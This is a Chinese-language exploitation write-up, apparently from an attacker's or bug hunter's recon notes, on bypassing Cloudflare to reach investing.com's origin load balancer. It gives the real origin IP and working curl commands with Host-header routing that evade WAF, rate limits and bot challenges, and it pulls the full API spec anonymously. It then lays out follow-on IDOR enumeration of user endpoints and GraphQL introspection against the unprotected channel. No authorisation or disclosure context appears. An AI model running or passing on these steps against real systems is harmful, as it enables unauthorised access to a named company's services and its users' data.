# Cloudflare 边缘整段绕过：源站 LB IP 字面量 + Host 头

## 一、前提与信道

| 项 | 值（本次实测） |
|---|---|
| 源站 LB IP | 34.149.87.153（GCP 转发规则；同时是 de.api.investing.com 的公开 A 记录） |
| 源站中间件回显 | `server: istio-envoy`、`Via: 1.1 google` |
| 边缘 | Cloudflare（managed challenge，`cf-mitigated`，正文 `Just a moment...`） |
| 凭据需求 | 无。零 Cookie / 零 Bearer / 零账号 |

请求形态三要素：

1. URL 用 **IP 字面量**：`https://34.149.87.153/<path>`
2. **不发 SNI**（IP 字面量下 curl.exe/Windows schannel 天然不发；Linux 上需 `--resolve` 或直连 IP 且不复用域名 SNI）
3. 业务主机放在 **Host 头**里，由 LB 做 vhost 路由

本机若跑 TUN/全局代理，一律加 `--noproxy "*"`。否则：
- 明文 HTTP + `Host: <domain>` → 被按 Host 重解回 CF（回 `server: cloudflare` + `cf-ray`）
- HTTPS + 域名 SNI（含 `--resolve domain:443:IP`）→ 被按 SNI 重解回 CF
- 只有「HTTPS + IP 字面量 URL + Host 头」能直达 IP 上的真实服务

## 二、五步复现（每步都有硬判据）

### 步骤 1 — 验信道：确认不是 CF

```bash
curl.exe -s -k -m 15 --noproxy "*" -D - -o NUL \
  -H "Host: api.investing.com" https://34.149.87.153/
```

```
HTTP/1.1 200 OK
server: istio-envoy
Via: 1.1 google
（无 cf-ray，无 cf-mitigated）
```

判据：`server: istio-envoy` + `Via: 1.1 google` + **无任何 CF 头**。
若出现 `cf-ray` → 请求仍经过 CF 边缘，检查 SNI / `--resolve`。

### 步骤 2 — Host 决定后端：被 CF 封死的主机在源站可用

```bash
curl.exe -s -k --noproxy "*" \
  -H "Host: gql.api.investing.com" \
  -H "Content-Type: application/json" \
  -X POST --data-binary '{"query":"{__typename}"}' \
  https://34.149.87.153/
```

```
HTTP/1.1 200 OK
server: istio-envoy
{"data":{"__typename":"Query"}}
```

对照公网 `https://gql.api.investing.com/`：CF managed challenge 403，完全不可达。

### 步骤 3 — 同一 URL 的 A/B 对照（决定性证据）

源站信道：

```bash
curl.exe -s -k --noproxy "*" \
  -H "Host: endpoints.investing.com" \
  "https://34.149.87.153/users/v1/users?ids=1&domain_id=1"
# → HTTP 400  38B  {"message":"no credentials provided"}
```

公网信道（同一路径、同一参数、同一零凭据）：

```bash
curl.exe -sk --noproxy "*" \
  "https://endpoints.investing.com/users/v1/users?ids=1&domain_id=1"
# → HTTP 403  5571B  "Just a moment..."   (cf managed challenge, cf-ray=...)
```

同一受保护 URL：CF 侧是挑战页，源站侧是业务 JSON。边缘防护被整段跳过。
注意 400≠失败：`no credentials provided` 说明已穿过边缘、进到 API 网关的鉴权层。

### 步骤 4 — 匿名拉全量 API 规范（绕过 CF bot/爬虫防护）

```bash
curl.exe -s -k --noproxy "*" \
  -H "Host: endpoints.investing.com" \
  -o swagger.json -w "%{http_code} %{size_download}\n" \
  https://34.149.87.153/swagger/swagger.json
```

```
200 1247422
Content-Type: application/json
{"components":{"parameters":{"AlertsAlertSettingID":{"description":"Alert Setting ID",...
```

1.24MB 完整 OpenAPI 零凭据可取。拿到路径清单后回流去打步骤 3 那类接口。

### 步骤 5 — 反证：排除“任意 Host 都通”的 default server

```bash
for h in zzqnotexist.investing.com api.investing.com www.investing.com; do
  echo -n "$h: "
  curl.exe -s -k --noproxy "*" -o NUL -w "%{http_code} %{size_download}\n" \
    -H "Host: $h" "https://34.149.87.153/users/v1/users?ids=1&domain_id=1"
done
```

```
zzqnotexist.investing.com: 404 0
api.investing.com:         404 0
www.investing.com:         404 0
```

不存在的 Host 与主站 Host 在同一路径一律 404 空体（且 `www` 打 `/members-admin/auth/getRegisterPopUp` 也 404，说明本 LB 没有 PHP 主站路由），
→ vhost 路由是真实配置表命中，不是通配兜底。**这一步不做，步骤 2/3 的结论不成立。**

## 三、为什么成立（根因）

Cloudflare 的保护只存在于「客户端 → CF 边缘」这一跳。源站 LB：

- 对公网 443 直连开放（且 IP 本身就在公网 DNS 里，不是隐蔽源站）
- 不校验来源是否为 CF（无 CF 源段 ACL）
- 不校验 `CF-Connecting-IP` / `Authenticated Origin Pull`（mTLS）
- 按 Host 头路由到不同业务后端（istio-envoy vhost）

于是 WAF、rate-limit、managed challenge、bot management 全部失效。
同类面：`gql.api`（CF 侧封死）、`endpoints.api`（CF 侧 challenge）、`/swagger/*`（CF 侧 bot 防护）一并解封。

## 四、失败原因对照表

| 现象 | 原因 | 处置 |
|---|---|---|
| 回 `server: cloudflare` / 有 `cf-ray` | 本机代理按 SNI 或 Host 改写了流量 | 加 `--noproxy "*"`；URL 改 IP 字面量；去掉 `--resolve domain:443:IP` |
| 一律 404 空体 | Host 不在该 LB 的 vhost 表 / 该 IP 不是这条链路入口 | DoH 逐子域解 A，找共用 LB IP；换 Host |
| 连接超时 | 源站设了 CF 源段 ACL（或已下线） | 本手法不成立；用第三方多国 TCP 探活确证不可达，止损 |
| 400 / 401 | 已穿过边缘，进到业务鉴权层 | 这不是失败；转为找凭据面/越权面 |
| 200 但正文是首页 HTML | Host 打到了静态站 vhost | 换业务 API 主机名（`*.api.*` / `api.*`） |

## 五、后续利用顺序

1. `/swagger/swagger.json` 或 `/openapi.json` 拉全量路径 → 圈出 `/users/*`、`/members*`、`/alerts*` 等含用户对象的接口
2. 零凭据打每个候选，用状态码区分「需凭据（400/401/403 业务体）」与「真未授权（200 + 数据）」
3. IDOR / 参数遍历只在**源站信道**上做（CF 侧限速与 challenge 已不生效，但注意别把源站 IP 打成被封对象）
4. GraphQL：`__typename` 打通后做 schema introspection（若未禁用），再枚举 user 类型查询

## 六、关系与来源

- 信道校准方法论见另一条 recon 条目：直连失败先用 check-host.net 多国 TCP 探活区分「本机劫持」与「源站不可达」；本条目是「源站可达」时的利用侧。
- 同一 `endpoints.*` 网关经**公网 CF** 的 swagger 未授权泄露是另一条 info-leak 条目；本条目证明即使 CF 对该路径做了 bot 防护，源站信道仍可取。
- 2026-11-06 19:21–19:35 UTC 采集，Windows 执行机 curl.exe 8.x，`--noproxy "*"` 直连。